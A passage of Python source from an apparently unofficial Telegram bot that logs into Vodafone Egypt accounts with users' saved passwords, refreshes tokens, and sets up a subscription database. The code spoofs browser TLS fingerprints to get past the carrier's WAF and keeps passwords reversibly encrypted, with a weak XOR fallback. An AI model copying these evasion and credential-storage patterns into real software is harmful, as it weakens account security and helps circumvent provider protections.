        for marker in (
            "invalid username or password",
            "invalid credentials",
            "invalid user credentials",
            "اسم المستخدم أو كلمة المرور",
            "بيانات الدخول غير صحيحة",
        )
    ):
        return 401
    if any(marker in lowered for marker in ("account is disabled", "account disabled", "temporarily disabled", "حسابك موقوف")):
        return 423
    if any(marker in lowered for marker in ("otp", "verification code", "one-time", "رمز التحقق", "كود التحقق")):
        return 428
    return 0


def _web_login_with_session(session: Any, phone: str, password: str) -> Tuple[int, Optional[Dict[str, Any]], str]:
    """تنفيذ Authorization Code Flow على أي Session (curl_cffi أو requests)."""
    params = {
        "client_id": WEB_LOGIN_CLIENT,
        "redirect_uri": WEB_LOGIN_REDIRECT,
        "state": uuid.uuid4().hex,
        "response_mode": "query",
        "response_type": "code",
        "scope": "openid",
        "nonce": uuid.uuid4().hex,
        "kc_locale": "en",
    }
    auth_resp = session.get(WEB_AUTH_URL, params=params, timeout=15, verify=SSL_VERIFY)
    if auth_resp.status_code != 200:
        return auth_resp.status_code, None, _visible_html_text(auth_resp.text)[:250]

    action = extract_form_action(auth_resp.text or "", WEB_AUTH_URL)
    if not action:
        return -2, None, "login form not found"

    login_resp = session.post(
        action,
        data={"username": phone, "password": password, "login": "Login"},
        timeout=15,
        allow_redirects=True,
        verify=SSL_VERIFY,
    )
    history_urls = [str(login_resp.url)]
    history_urls.extend(h.headers.get("location", "") for h in login_resp.history)
    code = _extract_authorization_code(history_urls)
    if not code:
        visible = _visible_html_text(login_resp.text)
        kind = _classify_login_html(visible)
        if kind:
            return kind, None, "invalid credentials" if kind == 401 else visible[:250]
        return login_resp.status_code or -3, None, visible[:250]

    token_resp = session.post(
        WEB_TOKEN_URL,
        data={
            "grant_type": "authorization_code",
            "code": code,
            "client_id": WEB_LOGIN_CLIENT,
            "redirect_uri": WEB_LOGIN_REDIRECT,
        },
        timeout=15,
        verify=SSL_VERIFY,
    )
    try:
        token_body = token_resp.json()
    except Exception:
        token_body = None
    return token_resp.status_code, token_body, _visible_html_text(token_resp.text)[:250]


def _web_login_sync(phone: str, password: str) -> Tuple[int, Optional[Dict[str, Any]], str]:
    """
    تسجيل دخول متزامن عبر بوابة الويب (Authorization Code Flow).
    بيجرّب curl_cffi بأكثر من بصمة متصفح، ولو المكتبة مش متاحة بيرجع لـ requests عادي.
    بيرجّع (status, token_json_or_None, تفاصيل آمنة للّوج).
    """
    last: Tuple[int, Optional[Dict[str, Any]], str] = (-1, None, "web login failed")
    curl_requests = None
    try:
        from curl_cffi import requests as curl_requests  # type: ignore
    except Exception as exc:  # noqa: BLE001
        logger.info("[LOGIN] curl_cffi غير متاحة (%s) — هنجرّب requests مباشرة", type(exc).__name__)

    if curl_requests is not None:
        for impersonate in ("chrome", "safari"):
            try:
                session = curl_requests.Session(impersonate=impersonate)
                status, body, detail = _web_login_with_session(session, phone, password)
                if status == 200 and isinstance(body, dict) and body.get("access_token"):
                    return status, body, detail
                last = (status, body, detail)
                # بيانات غلط أو محتاج OTP: مفيش فايدة نكرر ببصمة تانية
                if status in (401, 423, 428):
                    return last
            except Exception as exc:  # noqa: BLE001
                last = (-1, None, f"{type(exc).__name__}: {exc}"[:200])

    # fallback: requests عادي (ممكن ينجح لو الحماية مش مفعّلة على الطلب)
    try:
        session = create_turbo_session()
        session.headers.update(WEB_BROWSER_HEADERS)
        status, body, detail = _web_login_with_session(session, phone, password)
        if status == 200 and isinstance(body, dict) and body.get("access_token"):
            return status, body, detail
        if last[0] == -1 or status in (401, 423, 428):
            last = (status, body, detail)
    except Exception as exc:  # noqa: BLE001
        if last[0] == -1:
            last = (-1, None, f"{type(exc).__name__}: {exc}"[:200])
    return last


def _login_error_from_status(status: int, detail: str = "") -> ValueError:
    """ترجمة كود رفض تسجيل الدخول لرسالة عربية واضحة."""
    if status == 401:
        return ValueError("❌ الرقم أو كلمة المرور غلط. راجع البيانات وجرّب تاني.")
    if status == 423:
        return ValueError("🔒 الحساب مقفول مؤقتاً من فودافون. تواصل مع 888 أو جرّب بعد شوية.")
    if status == 428:
        return ValueError("📲 فودافون طالبة توثيق إضافي (OTP). افتح تطبيق فودافون ووافق على الدخول أو جرّب بعد شوية.")
    if status == 429:
        return ValueError("⏳ محاولات كتير في وقت قصير. استنى دقيقة وجرّب تاني.")
    if status in (0, -1):
        return ValueError("⏰ الاتصال بفودافون بطيء أو النت فصل. اتأكد من الإنترنت وجرّب تاني.")
    return ValueError(f"❌ فشل تسجيل الدخول (كود {status}).\n{(detail or '')[:180]}")


def _classify_keycloak_failure(status: int, body: Any, raw: str) -> ValueError:
    """يحوّل رد فودافون لاستثناء دقيق ومفهوم — من غير ما يلخبط كل الأخطاء في 'الباسورد غلط'."""
    err_code = ""
    err_desc = ""
    if isinstance(body, dict):
        err_code = str(body.get("error") or "")
        err_desc = str(body.get("error_description") or "")
    low = f"{err_code} {err_desc}".lower()
    raw_low = (raw or "").strip().lower()

    # 1) مشكلة في بيانات العميل (client_id/secret) — مش الباسورد
    if any(k in low for k in ("invalid_client", "unauthorized_client", "invalid client")):
        return _LoginProtocolError(
            "⚙️ فودافون رفضت بيانات عميل التطبيق (client credentials).\n"
            "راجع VODAFONE_CLIENT_SECRET_MAIN في .env أو حدّث البوت."
        )

    # 2) 403 = رفض من الحماية/WAF قبل التحقق من الباسورد أصلاً → نجرب مسار الويب
    if status == 403:
        return _MobileLoginForbidden(f"403 {err_desc or err_code or ''}".strip())

    # 3) الحساب مقفول/محظور مؤقتاً أو محتاج تفعيل
    if any(k in low for k in ("disabled", "locked", "temporarily", "too many failed", "brute")):
        return _LoginProtocolError(
            "🔒 حساب فودافون مقفول مؤقتاً (محاولات دخول خاطئة كتير أو حظر مؤقت).\n"
            "استنى 15–30 دقيقة، أو افتح تطبيق فودافون الرسمي وسجّل دخول مرة، وبعدين جرّب تاني."
        )
    if "not fully set up" in low or "required action" in low:
        return _LoginProtocolError(
            "🔐 حساب فودافون محتاج استكمال خطوة تحقق أولاً (OTP / تأكيد بيانات).\n"
            "افتح تطبيق فودافون الرسمي وسجّل دخول مرة من شبكة الموبايل، وبعدين جرّب تاني."
        )

    # 4) فودافون طالبة تحقق إضافي OTP/2FA
    if any(k in low for k in ("otp", "verification", "two-factor", "2fa", "authenticator")):
        return _LoginProtocolError(
            "🔐 فودافون طلبت تحقق إضافي (OTP) للحساب ده.\n"
            "افتح تطبيق فودافون الرسمي وسجّل دخول مرة من نفس الشبكة، أو جرّب من شبكة الموبايل."
        )

    # 5) فعلاً بيانات دخول غلط: لازم رد JSON واضح من Keycloak (invalid_grant)
    #    مش أي 401 عام (ممكن WAF/بوابة وسيطة ترجّع 401 بدون جسم JSON)
    if err_code == "invalid_grant" and "invalid user credentials" in low:
        return _InvalidCredentialsError("❌ الرقم أو كلمة المرور غلط. جرّب تاني.")
    if status == 401 and not err_code:
        return _LoginProtocolError(
            "🚫 فودافون رفضت الطلب (401) بدون رسالة خطأ واضحة — غالباً حماية الشبكة/الجهاز.\n"
            f"رد السيرفر: {(raw or '-')[:120]}"
        )

    if status == 429 or "too many requests" in raw_low:
        return ValueError("⏳ محاولات كتير في وقت قصير. استنى دقيقة وجرّب تاني.")

    if status in (0, -1) or status >= 500 or "timeout" in raw_low or "timed out" in raw_low:
        return _TransientLoginError("⏰ الاتصال بفودافون بطيء أو السيرفر مشغول. جرّب تاني.")

    if status == 200:
        return _LoginProtocolError(
            "⚠️ فودافون ردت بدون access_token — غالباً مطلوب تحقق إضافي (OTP) أو في تحديث للتطبيق."
        )
    return ValueError(f"❌ فشل تسجيل الدخول (كود {status}).\n{(err_desc or err_code)[:200]}")


async def login_vodafone_web(phone: str, password: str) -> Tuple[str, datetime]:
    """تسجيل دخول عبر بوابة الويب كمسار بديل عند رفض مسار التطبيق."""
    logger.info("[LOGIN] web attempt phone=%s", mask_phone(phone))
    status, body, detail = await asyncio.to_thread(_web_login_sync, phone, password)
    if status == 200 and isinstance(body, dict) and body.get("access_token"):
        return body["access_token"], token_expiry_from_response(body)
    logger.warning(
        "[LOGIN] web rejected status=%s detail=%s",
        status,
        (detail or "-")[:200],
    )
    raise _login_error_from_status(status, detail)


async def _login_vodafone_mobile_full(
    phone: str,
    password: str,
    client: str = "main",
) -> Dict[str, Any]:
    """المسار الأساسي: Password Grant على تطبيق فودافون (AnaVF) مع إعادة محاولة واحدة آمنة."""
    creds = CLIENT_MAIN if client == "main" else CLIENT_DISCOUNT
    payload = {
        "grant_type": "password",
        "username": phone,
        "password": password,
        **creds,
    }
    last_status = 0
    last_err = ""
    last_raw = ""
    last_body: Any = None
    # المحاولة الأولى: نفس هيدرات التطبيق الحالية.
    # المحاولة التانية (لو 403/5xx/شبكة): من غير هيدر msisdn وبهيدر دولي — بعض الأرقام بترفض الأولى.
    attempts = [
        {"msisdn": phone, "Accept-Encoding": "gzip"},
        {"msisdn": convert_to_intl(phone), "Accept-Encoding": "identity"},
        {"msisdn": None, "Accept-Encoding": "gzip"},
    ]
    for attempt_idx, extra_headers in enumerate(attempts):
        extra: Dict[str, str] = {
            "Content-Type": "application/x-www-form-urlencoded",
            "Accept-Encoding": extra_headers["Accept-Encoding"],
            "silentLogin": "true",
        }
        if extra_headers["msisdn"]:
            extra["msisdn"] = extra_headers["msisdn"]
        headers = build_base_headers(extra, fingerprint_msisdn=phone)
        status, body, raw = await async_request(
            "POST", TOKEN_URL, headers=headers,
            data=urlencode(payload).encode("utf-8"), timeout=25
        )
        if status == 200 and isinstance(body, dict) and body.get("access_token"):
            return {
                "access_token": body["access_token"],
                "expiry": token_expiry_from_response(body),
                "refresh_token": str(body.get("refresh_token") or ""),
                "source": "mobile",
            }
        err = ""
        if isinstance(body, dict):
            err = str(body.get("error_description") or body.get("error") or "")
        last_status, last_err, last_raw, last_body = status, err, raw or "", body
        # 401 = بيانات غلط: مفيش أي فايدة من إعادة المحاولة
        if status == 401 or "invalid_grant" in err or "Invalid user credentials" in err:
            break
        # 429 = محاولات كتير: منعملش ضغط زيادة
        if status == 429:
            break
        # لو أول محاولة نجحت في الوصول للسيرفر (401/429) توقفنا فوق، غير كده نجرب التانية
        if attempt_idx == 0 and status not in (-1, 0, 403, 408, 500, 502, 503, 504):
            break

    err = last_err
    logger.warning(
        "[LOGIN] token rejected status=%s error=%s raw=%s",
        last_status,
        err[:150] or "-",
        re.sub(r"\s+", " ", last_raw[:300]).strip() or "-",
    )
    raise _classify_keycloak_failure(last_status, last_body, last_raw)


async def _login_vodafone_mobile(
    phone: str,
    password: str,
    client: str = "main",
) -> Tuple[str, datetime]:
    """غلاف متوافق يرجع (access_token, expiry) فقط."""
    data = await _login_vodafone_mobile_full(phone, password, client)
    return data["access_token"], data["expiry"]


async def login_vodafone_full(
    phone: str,
    password: str,
    client: str = "main",
) -> Dict[str, Any]:
    """
    تسجيل الدخول الكامل ويرجّع dict فيه:
      access_token / expiry / refresh_token / source (mobile|web)
    لو مسار التطبيق رجّع 403 أو فشل شبكي، بيجرّب مسار الويب (للعميل الأساسي فقط).
    """
    ok, normalized = validate_phone(phone)
    if not ok:
        raise ValueError(normalized)
    phone = normalized
    try:
        return await _login_vodafone_mobile_full(phone, password, client)
    except (_MobileLoginForbidden, _MobileLoginTransient) as mobile_exc:
        if client != "main":
            if isinstance(mobile_exc, _MobileLoginForbidden):
                raise ValueError(
                    "❌ فودافون رفضت الدخول لنظام الخصم (403).\n"
                    "استنى شوية وجرّب تاني."
                ) from mobile_exc
            raise ValueError(str(mobile_exc)) from mobile_exc
        logger.warning(
            "[LOGIN] mobile rejected -> web fallback phone=%s reason=%s",
            mask_phone(phone),
            str(mobile_exc)[:150],
        )
        try:
            status, body, detail = await asyncio.to_thread(_web_login_sync, phone, password)
        except Exception as exc:  # noqa: BLE001
            logger.warning("[LOGIN] web fallback crashed: %s", str(exc)[:200])
            if isinstance(mobile_exc, _MobileLoginTransient):
                raise ValueError(str(mobile_exc)) from exc
            raise ValueError(
                "❌ فودافون رفضت تسجيل الدخول (403) من مسار التطبيق والويب.\n"
                "جرّب تدخل من تطبيق فودافون الرسمي مرة، أو استنى 15 دقيقة وجرّب تاني."
            ) from exc
        if status == 200 and isinstance(body, dict) and body.get("access_token"):
            expiry = token_expiry_from_response(body)
            logger.info(
                "[LOGIN] web fallback success phone=%s expiry=%s",
                mask_phone(phone),
                expiry.strftime("%Y-%m-%d %H:%M:%S"),
            )
            return {
                "access_token": body["access_token"],
                "expiry": expiry,
                "refresh_token": str(body.get("refresh_token") or ""),
                "source": "web",
            }
        logger.warning(
            "[LOGIN] web rejected status=%s detail=%s",
            status,
            (detail or "-")[:200],
        )
        if status in (401, 423, 428, 429):
            raise _login_error_from_status(status, detail)
        if isinstance(mobile_exc, _MobileLoginTransient):
            raise ValueError(str(mobile_exc)) from mobile_exc
        raise ValueError(
            "❌ فودافون رفضت تسجيل الدخول (403) من مسار التطبيق والويب.\n"
            "جرّب تدخل من تطبيق فودافون الرسمي مرة، أو استنى 15 دقيقة وجرّب تاني."
        )
    except ValueError:
        raise


async def login_vodafone(
    phone: str,
    password: str,
    client: str = "main",
) -> Tuple[str, datetime]:
    """
    تسجيل الدخول والحصول على access_token ببصمة ثابتة لنفس الرقم.
    client: "main" (AnaVF) أو "discount" (ana-vodafone-app)
    """
    data = await login_vodafone_full(phone, password, client)
    return data["access_token"], data["expiry"]


# ------------------------------------------------------------------------------
#  أقفال تجديد الجلسة (تمنع تسجيل دخول متكرر/متزامن لنفس الرقم)
# ------------------------------------------------------------------------------
_REFRESH_LOCKS: Dict[Tuple[int, str], asyncio.Lock] = {}
_BACKGROUND_REFRESH_TASKS: Dict[Tuple[int, str], asyncio.Task] = {}
_REFRESH_FAILURE_UNTIL: Dict[Tuple[int, str], float] = {}
_REFRESH_FAIL_COOLDOWN = 45.0


def _get_refresh_lock(user_id: int, phone: str) -> asyncio.Lock:
    key = (int(user_id), str(phone))
    lock = _REFRESH_LOCKS.get(key)
    if lock is None:
        lock = asyncio.Lock()
        _REFRESH_LOCKS[key] = lock
    return lock


def _user_data_from_session(user_id: int, phone: str, data: Dict[str, Any], account_name: str = "") -> Dict[str, Any]:
    """توحيد شكل الجلسة الراجعة من أي مسار تسجيل/تجديد."""
    name = (account_name or "").strip()
    if not name or name in ("بطل", "VF-app", "صديقي"):
        name = (
            extract_name_from_jwt(data.get("access_token", ""), "")
            or get_saved_account_name(user_id, phone)
            or "صديقي"
        )
    return {
        "phone": phone,
        "access_token": data["access_token"],
        "token_expiry": data["expiry"],
        "account_name": name,
        "refresh_token": data.get("refresh_token", ""),
        "source": data.get("source", "mobile"),
    }


async def _refresh_with_refresh_token(user_id: int, phone: str) -> Optional[Dict[str, Any]]:
    """تجديد التوكن باستخدام refresh_token المحفوظ من غير ما نطلب الباسورد."""
    saved = get_saved_refresh_token(user_id, phone)
    if not saved or not saved.get("refresh_token"):
        return None
    source = saved.get("source") or "mobile"
    if source == "web":
        url = WEB_TOKEN_URL
        payload = {
            "grant_type": "refresh_token",
            "refresh_token": saved["refresh_token"],
            "client_id": WEB_LOGIN_CLIENT,
        }
    else:
        url = TOKEN_URL
        payload = {
            "grant_type": "refresh_token",
            "refresh_token": saved["refresh_token"],
            **CLIENT_MAIN,
        }
    headers = build_base_headers(
        {
            "Content-Type": "application/x-www-form-urlencoded",
            "Accept-Encoding": "gzip",
            "msisdn": phone,
        },
        fingerprint_msisdn=phone,
    )
    status, body, raw = await async_request(
        "POST", url, headers=headers, data=payload, timeout=20
    )
    if status == 200 and isinstance(body, dict) and body.get("access_token"):
        return {
            "access_token": body["access_token"],
            "expiry": token_expiry_from_response(body),
            "refresh_token": str(body.get("refresh_token") or saved["refresh_token"]),
            "source": source,
        }
    logger.info(
        "[SESSION_REFRESH_TOKEN] rejected phone=%s status=%s",
        mask_phone(phone),
        status,
    )
    return None


async def refresh_or_login(
    user_id: int,
    phone: str,
    *,
    force_password: Optional[str] = None,
) -> Optional[Dict[str, Any]]:
    """
    محرك الجلسة بدون تسجيل خروج (مع قفل لكل رقم لمنع الطلبات المتزامنة):
      1) لو فيه توكن صالح في القاعدة نستخدمه.
      2) نجرّب refresh_token الأول (من غير باسورد).
      3) بعدها نجدّد بكلمة المرور المشفّرة.
      4) لو مفيش، نرجّع None (يطلب من المستخدم يسجّل دخول).
    """
    ok, normalized = validate_phone(phone)
    if ok:
        phone = normalized
    lock = _get_refresh_lock(user_id, phone)
    fail_key = (int(user_id), phone)
    async with lock:
        # فحص مزدوج بعد القفل: يمكن عملية تانية جدّدت التوكن بالفعل
        from_db_token = get_valid_token(user_id, phone)
        if from_db_token and not force_password:
            expiry = get_token_expiry(user_id, phone)
            if expiry and expiry - now_cairo() > timedelta(seconds=TOKEN_REFRESH_THRESHOLD):
                _REFRESH_FAILURE_UNTIL.pop(fail_key, None)
                return {
                    "phone": phone,
                    "access_token": from_db_token,
                    "token_expiry": expiry,
                    "account_name": get_saved_account_name(user_id, phone) or extract_name_from_jwt(from_db_token),
                }
        # بعد فشل تجديد/دخول: نهدّي المحاولات لمدة قصيرة عشان الأزرار ما تتعلقش في كل ضغطة
        if not force_password and time.monotonic() < _REFRESH_FAILURE_UNTIL.get(fail_key, 0.0):
            return None

        def _persist_session(session: Dict[str, Any], password_value: Optional[str] = None) -> None:
            # بنحدّث التوكن المحفوظ للرقم، وبنحدّث صف المستخدم النشط فقط لو الرقم ده هو النشط
            save_token(
                user_id, phone, session["access_token"], session["token_expiry"],
                refresh_token=session.get("refresh_token", ""), source=session.get("source", "mobile"),
            )
            if _active_number(user_id) == phone:
                save_user(
                    user_id, phone, session["access_token"], session["token_expiry"],
                    session["account_name"], refresh_token=session.get("refresh_token", ""),
                    source=session.get("source", "mobile"),
                )
            elif session["account_name"] not in ("", "صديقي", "بطل", "VF-app"):
                save_number(user_id, phone, session["account_name"])
            if password_value:
                save_password(user_id, phone, password_value)

        attempted_refresh = False
        # 1) refresh_token
        if not force_password:
            saved_refresh = get_saved_refresh_token(user_id, phone)
            if saved_refresh and saved_refresh.get("refresh_token"):
                attempted_refresh = True
                try:
                    refreshed_data = await _refresh_with_refresh_token(user_id, phone)
                except Exception as exc:  # noqa: BLE001
                    logger.debug(f"refresh_token attempt failed: {exc}")
                    refreshed_data = None
                if refreshed_data:
                    session = _user_data_from_session(user_id, phone, refreshed_data)
                    _persist_session(session)
                    _REFRESH_FAILURE_UNTIL.pop(fail_key, None)
                    log_action(user_id, "TOKEN_AUTO_REFRESH", mask_phone(phone))
                    return session

        # 2) كلمة المرور
        password = force_password or get_saved_password(user_id, phone)
        if not password:
            if attempted_refresh:
                _REFRESH_FAILURE_UNTIL[fail_key] = time.monotonic() + _REFRESH_FAIL_COOLDOWN
            return None
        try:
            data = await login_vodafone_full(phone, password, "main")
        except _InvalidCredentialsError as exc:
            logger.warning(
                "[SESSION_RELOGIN] invalid saved credentials phone=%s error=%s",
                mask_phone(phone), str(exc)[:200],
            )
            log_action(user_id, "SESSION_RELOGIN_INVALID", mask_phone(phone))
            # الباسورد المحفوظ مرفوض فعلاً: نمسحه عشان مانكررش محاولات خاطئة نقفل الحساب
            if not force_password:
                delete_saved_password(user_id, phone)
            return None
        except Exception as exc:  # noqa: BLE001
            logger.warning(
                "[SESSION_RELOGIN] failed phone=%s error=%s",
                mask_phone(phone),
                str(exc)[:200],
            )
            log_action(user_id, "SESSION_RELOGIN_FAIL", f"{mask_phone(phone)}: {exc}")
            if not force_password:
                _REFRESH_FAILURE_UNTIL[fail_key] = time.monotonic() + _REFRESH_FAIL_COOLDOWN
            return None

        session = _user_data_from_session(user_id, phone, data)
        _persist_session(session, password)
        _REFRESH_FAILURE_UNTIL.pop(fail_key, None)
        return session


async def ensure_valid_session(
    update: Update,
    user_id: int,
    context: Optional[ContextTypes.DEFAULT_TYPE] = None,
) -> Optional[Dict[str, Any]]:
    """يضمن وجود جلسة صالحة للمستخدم الحالي، وإلا يعرض شاشة الدخول."""
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id, context)
        return None

    if now_cairo() < (user["token_expiry"] - timedelta(seconds=60)):
        return user

    refreshed = await refresh_or_login(user_id, user["phone"])
    if refreshed:
        return refreshed

    delete_user(user_id)
    await send_message(update, user_id, "⏰ انتهت صلاحية جلستك. سجّل الدخول تاني 🙏")
    await show_login_screen(update, user_id, context)
    return None


def _schedule_background_refresh(user_id: int, phone: str) -> None:
    """تشغيل تجديد التوكن في الخلفية بدون تعطيل استجابة الأزرار."""
    key = (int(user_id), str(phone))
    task = _BACKGROUND_REFRESH_TASKS.get(key)
    if task and not task.done():
        return

    async def _job() -> None:
        try:
            await refresh_or_login(user_id, phone)
        except Exception as exc:  # noqa: BLE001
            logger.debug(f"background refresh failed: {exc}")
        finally:
            _BACKGROUND_REFRESH_TASKS.pop(key, None)

    try:
        _BACKGROUND_REFRESH_TASKS[key] = asyncio.create_task(_job())
    except RuntimeError:
        # مفيش event loop شغّال (نادر) — نتجاهل بهدوء
        pass


async def ensure_fresh_token(user_id: int) -> None:
    """
    شبكة أمان للجلسة (Zero-Logout):
      • التوكن لسه صالح أكتر من 45 ثانية → نجدده في الخلفية فوراً بدون تعطيل الزر.
      • التوكن خلص أو فاضله أقل من 45 ثانية → نجدده ونستناه عشان العملية تنجح.
    """
    user = get_user(user_id)
    if not user:
        return
    try:
        expiry = user["token_expiry"]
    except Exception:
        return
    remaining = (expiry - now_cairo()).total_seconds()
    if remaining > TOKEN_REFRESH_THRESHOLD:
        return
    if remaining > 45:
        # لسه صالح للاستخدام: نرجّع التحكم فوراً ونجدد في الخلفية
        _schedule_background_refresh(user_id, user["phone"])
        return
    try:
        refreshed = await refresh_or_login(user_id, user["phone"])
    except Exception as exc:  # noqa: BLE001
        logger.debug(f"ensure_fresh_token failed: {exc}")
        return
    if refreshed:
        ctx_pop(user_id, "dash")
        log_action(user_id, "TOKEN_AUTO_REFRESH", mask_phone(user["phone"]))


async def get_token_for_number(user_id: int, phone: str) -> Optional[str]:
    """توكن صالح لأي رقم محفوظ (للتحويل بين الأرقام)."""
    ok, normalized = validate_phone(phone)
    if ok:
        phone = normalized
    token = get_valid_token(user_id, phone)
    if token:
        expiry = get_token_expiry(user_id, phone)
        if expiry and expiry - now_cairo() > timedelta(seconds=60):
            return token
    refreshed = await refresh_or_login(user_id, phone)
    return refreshed["access_token"] if refreshed else None


# ==============================================================================
#  أدوات استخراج بيانات الخط من فودافون
# ==============================================================================
async def fetch_vodafone_customer_name(token: str, phone: str, fallback_name: str = "صديقي") -> str:
    """جلب الاسم الحقيقي لصاحب الخط من التوكن أو بروفايل العميل."""
    jwt_name = extract_name_from_jwt(token, "")
    if jwt_name and jwt_name not in ("بطل", "صديقي"):
        return jwt_name
    info = await get_line_info(token, phone)
    if info and info.get("success") and (info.get("full_name") or "").strip():
        return str(info["full_name"]).strip()
    return fallback_name


async def detect_system_type(token: str, phone: str) -> str:
    """معرفة اسم النظام الحقيقي للخط مع كاش لتقليل الطلبات."""
    cache_key = str(phone)
    cached = SYSTEM_CACHE.get(cache_key)
    if cached and (time.time() - cached[0]) < SYSTEM_CACHE_TTL:
        return cached[1]

    tariff = extract_tariff_from_jwt(token)
    system = translate_system(tariff) if tariff else "غير محدد"

    if system == "غير محدد":
        data = await get_dashboard_data(token, phone)
        if isinstance(data, dict) and data.get("system"):
            system = translate_system(data.get("system")) or "غير محدد"

    SYSTEM_CACHE[cache_key] = (time.time(), system)
    return system


# ==============================================================================
#  القسم 3 : طبقة قاعدة البيانات (WAL Mode)
# ==============================================================================
"""
قاعدة بيانات واحدة موحّدة لكل شيء:
  users / saved_numbers / saved_tokens / saved_passwords / subscriptions
  trial_users / banned_users / admins / levels_control / scheduled_discounts
  fixed_discounts / bot_settings / ui_settings / payment_requests / activity_log
"""


_DB_WAL_READY = False


def get_db_connection() -> sqlite3.Connection:
    """اتصال SQLite سريع وآمن تحت الضغط (WAL يُفعّل مرة واحدة + busy_timeout قبل أي قفل)."""
    global _DB_WAL_READY
    conn = sqlite3.connect(str(DB_PATH), timeout=30, check_same_thread=False)
    conn.row_factory = sqlite3.Row
    try:
        # busy_timeout الأول عشان أي انتظار لقفل ينتظر بدل ما يرمي database is locked
        conn.execute("PRAGMA busy_timeout=30000;")
        conn.execute("PRAGMA synchronous=NORMAL;")
        conn.execute("PRAGMA foreign_keys=ON;")
        if not _DB_WAL_READY:
            conn.execute("PRAGMA journal_mode=WAL;")
            _DB_WAL_READY = True
    except Exception:
        pass
    return conn


# مشفّر كلمات المرور: Fernet بمفتاح مستقل عن BOT_TOKEN (مع فك صيغة XOR القديمة للترحيل)
PASSWORD_CIPHER = PasswordCipher(DATA_DIR, BOT_TOKEN)
if not PASSWORD_CIPHER.available:
    logger.warning("⚠️ تشفير Fernet غير متاح (%s) — هستخدم تشفير XOR القديم مؤقتاً.", PASSWORD_CIPHER.error)


def _legacy_xor_encrypt(password: str) -> str:
    """تشفير XOR القديم — fallback فقط لو مكتبة تشفير مش متاحة على الجهاز."""
    key = hashlib.sha256(BOT_TOKEN.encode()).digest()
    raw = str(password).encode("utf-8")
    out = bytes(b ^ key[i % len(key)] for i, b in enumerate(raw))
    return base64.b64encode(out).decode()


def encrypt_password(password: str) -> str:
    """تشفير كلمة المرور: Fernet إن أمكن وإلا XOR القديم كحل احتياطي."""
    if PASSWORD_CIPHER.available:
        return PASSWORD_CIPHER.encrypt(password)
    return _legacy_xor_encrypt(password)


def decrypt_password(encrypted: str) -> str:
    """فك تشفير كلمة المرور: يدعم Fernet الجديد + XOR القديم."""
    if not encrypted:
        return ""
    plain = PASSWORD_CIPHER.decrypt(encrypted)
    if plain:
        return plain
    # fallback مباشر لو الـ cipher غير متاح أو فيه مفتاح قديم
    try:
        data = base64.b64decode(str(encrypted).encode("ascii"), validate=False)
    except Exception:
        return ""
    keys = [hashlib.sha256((BOT_TOKEN or "").encode()).digest()]
    for env_name in ("BOT_TOKEN_OLD", "LEGACY_BOT_TOKEN"):
        val = (os.getenv(env_name) or "").strip()
        if val:
            keys.append(hashlib.sha256(val.encode()).digest())
    for key in keys:
        try:
            text = bytes(b ^ key[i % len(key)] for i, b in enumerate(data)).decode("utf-8")
        except Exception:
            continue
        if text and all(ch.isprintable() for ch in text):
            return text
    return ""


def migrate_legacy_passwords() -> int:
    """يعيد تشفير أي كلمات مرور قديمة (XOR/Base64) إلى Fernet بعد نجاح فكّها."""
    if not PASSWORD_CIPHER.available:
        return 0
    migrated = 0
    specs = (
        ("saved_passwords", ("telegram_id", "number"), "password_encrypted"),
        ("fixed_discounts", ("phone",), "password_enc"),
    )
    for table, key_cols, secret_col in specs:
        try:
            with _closing_db_connection() as conn:
                cols = ", ".join(key_cols)
                rows = conn.execute(
                    f"SELECT {cols}, {secret_col} AS secret FROM {table}"
                ).fetchall()
                for row in rows:
                    blob = row["secret"]
                    if not blob or not PASSWORD_CIPHER.is_legacy(blob):
                        continue
                    plain = PASSWORD_CIPHER.decrypt(blob)
                    if not plain:
                        continue
                    where = " AND ".join(f"{col} = ?" for col in key_cols)
                    params = [PASSWORD_CIPHER.encrypt(plain)] + [row[col] for col in key_cols]
                    conn.execute(
                        f"UPDATE {table} SET {secret_col} = ? WHERE {where}", params
                    )
                    migrated += 1
        except Exception as exc:  # noqa: BLE001
            logger.warning("[CRYPTO] migrate %s skipped: %s", table, exc)
    if migrated:
        logger.info("[CRYPTO] migrated %s legacy password(s) to Fernet", migrated)
    return migrated


@contextmanager
def _closing_db_connection():
    """اتصال SQLite بيتقفل فعليًا بعد الاستخدام (commit/rollback + close)."""
    conn = get_db_connection()
    try:
        yield conn
        conn.commit()
    except Exception:
        conn.rollback()
        raise
    finally:
        conn.close()


def init_db() -> None:
    """إنشاء كل الجداول المطلوبة إن لم تكن موجودة."""
    with _closing_db_connection() as conn:
        c = conn.cursor()

        # ------------------------- المستخدمون -------------------------
        c.execute("""
            CREATE TABLE IF NOT EXISTS users (
                telegram_id   INTEGER PRIMARY KEY,
                phone         TEXT,
                access_token  TEXT,
                token_expiry  TEXT,
                account_name  TEXT DEFAULT '',
                current_number TEXT DEFAULT '',
                updated_at    TEXT
            )
        """)

        # ------------------------- الأرقام المحفوظة -------------------------
        c.execute("""
            CREATE TABLE IF NOT EXISTS saved_numbers (
                telegram_id  INTEGER,
                number       TEXT,
                account_name TEXT DEFAULT '',
                added_at     TEXT,
                PRIMARY KEY (telegram_id, number)
            )
        """)


        # ------------------------- التوكنات -------------------------
        c.execute("""
            CREATE TABLE IF NOT EXISTS saved_tokens (
                user_id  INTEGER,
                number   TEXT,
                token    TEXT,
                expiry   TEXT,
                PRIMARY KEY (user_id, number)
            )
        """)

        # ------------------------- كلمات المرور المشفّرة -------------------------
        c.execute("""
            CREATE TABLE IF NOT EXISTS saved_passwords (
                telegram_id      INTEGER,
                number           TEXT,
                password_encrypted TEXT,
                expiry           TEXT,
                PRIMARY KEY (telegram_id, number)
            )
        """)

        # ------------------------- الاشتراكات -------------------------
        c.execute("""
            CREATE TABLE IF NOT EXISTS subscriptions (
                telegram_id INTEGER PRIMARY KEY,
                expiry      TEXT,
                status      TEXT DEFAULT 'active',
                remaining_seconds INTEGER DEFAULT 0,
                plan        TEXT DEFAULT 'paid',
                started_at  TEXT,
                updated_at  TEXT
            )
        """)

        # ------------------------- التجربة المجانية -------------------------
        c.execute("""
            CREATE TABLE IF NOT EXISTS trial_users (
                telegram_id INTEGER PRIMARY KEY,
                started_at  TEXT,
                expiry      TEXT,
                used        INTEGER DEFAULT 1,
                note        TEXT DEFAULT ''
            )
        """)

        # ------------------------- المحظورون -------------------------
        c.execute("""
            CREATE TABLE IF NOT EXISTS banned_users (
                telegram_id INTEGER PRIMARY KEY,
                reason      TEXT DEFAULT '',
                banned_at   TEXT
            )
        """)

